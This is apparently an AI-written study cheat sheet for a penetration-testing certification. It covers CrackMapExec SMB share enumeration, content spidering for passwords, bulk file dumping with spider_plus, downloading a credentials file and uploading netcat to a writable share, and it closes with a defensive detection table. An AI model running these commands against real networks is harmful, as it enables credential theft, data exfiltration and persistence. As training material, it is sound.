
---

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "SMB"
  - "File Transfers"
date: "2026-09-04"
status: complete
difficulty: intermediate
---

# SMB Share Spidering & File Transfers

> **🎯 Objective:** Automate the discovery, extraction, and uploading of files within accessible SMB shares to find sensitive data and establish persistence.

---

## 📋 Overview

Shared folders are a primary vector for data exfiltration and credential discovery in Active Directory. Manually browsing shares is inefficient. CrackMapExec provides built-in spidering flags and dedicated modules to automate the enumeration and extraction of files based on patterns, regex, or bulk dumping.

**Key Concepts:**
- Share Permission Enumeration (`--shares`)
- Targeted Spidering (`--spider`, `--pattern`, `--content`)
- Bulk Spidering & Dumping (`-M spider_plus`)
- File Transfer (`--get-file`, `--put-file`)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Identify Accessible Shares
First, determine which shares your compromised account can read or write to.
```bash
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' --shares
```
*Look for `READ` or `READ,WRITE` permissions on non-default shares (e.g., `IT`, `HR`, `Backups`).*

---

## 💥 Phase 2: Targeted Spidering (The `--spider` Flag)

Use the built-in `--spider` flag for quick, targeted searches within a specific share.

### Search by File Extension (Pattern)
```bash
# Find all files containing "txt" in the name within the "IT" share
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' --spider IT --pattern txt
```

### Search by File Content (Regex)
```bash
# Search INSIDE files within the "IT" share for the word "Encrypt" or "password"
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' --spider IT --content --regex "Encrypt|password"
```
> [!TIP] Regex Pro-Tip
> Use `--regex .` to simply list *every* file and directory in the share, acting as a quick recursive `dir` command.

---

## ⚔️ Phase 3: Bulk Spidering (The `spider_plus` Module)

When you want a comprehensive map of *all* files across *all* accessible shares, use the `spider_plus` module.

### 1. Map Files (Read-Only, Default)
```bash
# Excludes noisy system shares and outputs a JSON map to /tmp/cme_spider_plus/
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL
```

### 2. Dump All Files (Read & Write)
```bash
# Downloads all accessible files (under the MAX_FILE_SIZE limit) to your local machine
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' -M spider_plus -o EXCLUDE_DIR=ADMIN$,IPC$,print$,NETLOGON,SYSVOL READ_ONLY=false
```

### Module Options Reference
| Option | Description | Default |
|---|---|---|
| `READ_ONLY` | If `false`, downloads the files. If `true`, only maps them. | `True` |
| `EXCLUDE_DIR` | Comma-separated list of shares to ignore. | `print$` |
| `EXCLUDE_EXTS` | Comma-separated list of file extensions to ignore. | `ico,lnk` |
| `MAX_FILE_SIZE` | Maximum file size in bytes to download (prevents filling your disk). | `51200` |
| `OUTPUT_FOLDER` | Local directory where the JSON map and files are saved. | `/tmp/cme_spider_plus` |

---

## 📥 Phase 4: Manual File Transfers

For precise, single-file transfers, use the dedicated get/put flags.

### Download a File (`--get-file`)
```bash
# Syntax: --share <SHARE_NAME> --get-file <REMOTE_PATH> <LOCAL_PATH>
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' --share IT --get-file Creds.txt ./Creds.txt
```

### Upload a File (`--put-file`)
*Requires `WRITE` permission on the target share.*
```bash
# Syntax: --share <SHARE_NAME> --put-file <LOCAL_PATH> <REMOTE_FILENAME>
crackmapexec smb <TARGET_IP> -u <user> -p '<password>' --share IT --put-file /tmp/nc.exe nc.exe
```
> [!WARNING] Timeout Issues
> If transferring large files fails, increase the SMB timeout: `--smb-timeout 10`

---

## 🗺️ Exam Mental Model

```text
Enumerate Shares (--shares) -> Identify READ/WRITE targets -> Targeted Search (--spider --content) OR Bulk Map (-M spider_plus) -> Extract Juicy Files (--get-file) -> Decode/Analyze -> Pivot.
```

> [!SUCCESS] SMB Spidering Rule of Thumb
> Always check files that appear "encrypted" or garbled. A string like `ZWxpZXNlcjpTdXBlck...` is almost always **Base64**. Decode it immediately (`echo "string" | base64 -d`).

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| Mass Share Spidering | SIEM alerts on high-volume SMB `IRP_MJ_DIRECTORY_CONTROL` requests from a single source. | Implement strict share-level ACLs (Access Control Lists). Remove "Everyone" or "Domain Users" read access from non-essential shares. |
| Sensitive Data in Shares | DLP (Data Loss Prevention) tools flagging credit card numbers, SSNs, or password patterns in file shares. | Regularly scan shares for sensitive data. Enforce a "Clean Desk" and "Clean Share" policy. |
| Unauthorized File Uploads | File Integrity Monitoring (FIM) alerting on new `.exe`, `.ps1`, or `.bat` files in writable shares. | Remove `WRITE` permissions for standard users on all shares except dedicated, monitored drop boxes. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. `--shares` tells you *where* you can go; `--spider` helps you find *what* is there.
> 2. Use `--content --regex` to search *inside* files, not just their names.
> 3. The `spider_plus` module is best for bulk mapping/downloading, while `--spider` is best for quick, targeted queries.
> 4. `--get-file` and `--put-file` require the `--share <NAME>` flag to work correctly.
> 5. Always decode Base64 strings found in text files; they often hide plaintext credentials.

---

## 🔗 Related Topics

- [[Impacket: smbclient.py]]
- [[Post-Exploitation: Data Exfiltration Techniques]]
- [[Linux: Base64 Encoding & Decoding]]
- [[Active Directory: SMB Share Permissions]]

---

## 🧪 Practice

- [ ] Run `--shares` against a target and identify a share with `READ,WRITE` permissions.
- [ ] Use `--spider` with `--content --regex` to find a specific keyword inside a file within that share.
- [ ] Use `--get-file` to download the identified file to your local machine.
- [ ] Run the `spider_plus` module with `READ_ONLY=false` to dump the contents of a share, and inspect the output directory.
```

Let me know when you are ready for the final section on using CrackMapExec through a proxy, or if you want to practice decoding that Base64 string from the lecture!